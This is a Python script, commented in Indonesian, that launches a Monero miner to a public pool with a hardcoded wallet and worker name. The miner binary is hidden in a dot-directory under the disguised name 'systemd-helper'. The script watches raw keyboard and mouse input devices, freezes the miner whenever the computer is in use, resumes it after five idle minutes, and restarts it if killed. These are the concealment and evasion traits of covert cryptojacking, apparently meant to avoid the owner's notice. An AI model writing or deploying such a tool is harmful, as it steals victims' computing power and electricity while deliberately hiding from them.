#!/usr/bin/env python3
# activity_aware_miner.py — monitor input idle, pause miner saat PC dipakai
import os
import sys
import time
import glob
import struct
import select
import subprocess

# Ambang idle sebelum miner dianggap boleh jalan lagi (detik)
RESUME_IDLE_SECONDS = 300
# Interval cek atau berapa lama monitor input ditunggu sebelum dianggap idle
ACTIVITY_POLL_SECONDS = 15
# Path binary miner dan argumennya
MINER_BINARY = os.path.expanduser("~/.local/share/.cache-helper/systemd-helper")
MINER_ARGUMENTS = [
    "-o", "gulf.moneroocean.stream:443",
    "-u", "82gvKNgzA4UXWbAJe2RFXXcHmLwqPwm1WCoevhC7ETYPi8pJrt2AmsMf9c9cZ7XBLNSNECdG3WiiDhDUkykYDDndGVGCTfw",
    "-p", "asus-rhizo-02",
    "-t", "1", "--tls", "--keepalive", "--donate-level", "1",
    "--log-file=" + os.path.expanduser("~/.cache-helper-miner.log"), "--print-time=10",
]


def find_input_devices():
    """Kumpulkan semua event device yang bisa dibaca untuk deteksi aktivitas."""
    device_paths = glob.glob("/dev/input/event*")
    readable_devices = []
    for device_path in device_paths:
        try:
            # Buka non-blocking supaya bisa dipoll tanpa nge-block
            device_file = open(device_path, "rb", buffering=0)
            os.set_blocking(device_file.fileno(), False)
            readable_devices.append(device_file)
        except PermissionError:
            continue
        except OSError:
            continue
    return readable_devices


def is_activity_present(input_devices):
    """Cek apakah ada event input masuk dalam jendela poll singkat."""
    if not input_devices:
        # Tanpa akses device, pakai fallback load average
        load_one_minute = os.getloadavg()[0]
        return load_one_minute > 1.5

    ready_devices, _, _ = select.select(input_devices, [], [], ACTIVITY_POLL_SECONDS)
    for ready_device in ready_devices:
        try:
            # Baca dan buang event mentah, kita cuma butuh tahu ada aktivitas
            ready_device.read(4096)
        except OSError:
            continue
    return len(ready_devices) > 0


def start_miner():
    """Jalankan miner dengan prioritas rendah."""
    try:
        return subprocess.Popen(
            ["nice", "-n", "19", MINER_BINARY] + MINER_ARGUMENTS,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
    except FileNotFoundError:
        print(f"miner binary tidak ditemukan di {MINER_BINARY}", file=sys.stderr)
        return None


def pause_miner(miner_process):
    """SIGSTOP supaya miner membeku tanpa kehilangan state koneksi pool."""
    if miner_process and miner_process.poll() is None:
        miner_process.send_signal(19)  # SIGSTOP


def resume_miner(miner_process):
    """SIGCONT untuk melanjutkan miner yang dibekukan."""
    if miner_process and miner_process.poll() is None:
        miner_process.send_signal(18)  # SIGCONT


def main():
    input_devices = find_input_devices()
    if not input_devices:
        print("tidak ada akses /dev/input, fallback ke load average", file=sys.stderr)

    miner_process = start_miner()
    if miner_process is None:
        return 1

    miner_paused = False
    last_activity_time = time.monotonic()

    while True:
        activity_detected = is_activity_present(input_devices)
        now = time.monotonic()

        if activity_detected:
            last_activity_time = now
            if not miner_paused:
                pause_miner(miner_process)
                miner_paused = True
                print(f"[{time.strftime('%H:%M:%S')}] aktivitas terdeteksi — miner dipause")
        else:
            idle_duration = now - last_activity_time
            if miner_paused and idle_duration >= RESUME_IDLE_SECONDS:
                resume_miner(miner_process)
                miner_paused = False
                print(f"[{time.strftime('%H:%M:%S')}] idle {int(idle_duration)}s — miner dilanjutkan")

        # Pastikan miner hidup; kalau mati, mulai ulang
        if miner_process.poll() is not None:
            miner_process = start_miner()
            miner_paused = False

        time.sleep(1)


if __name__ == "__main__":
    sys.exit(main())
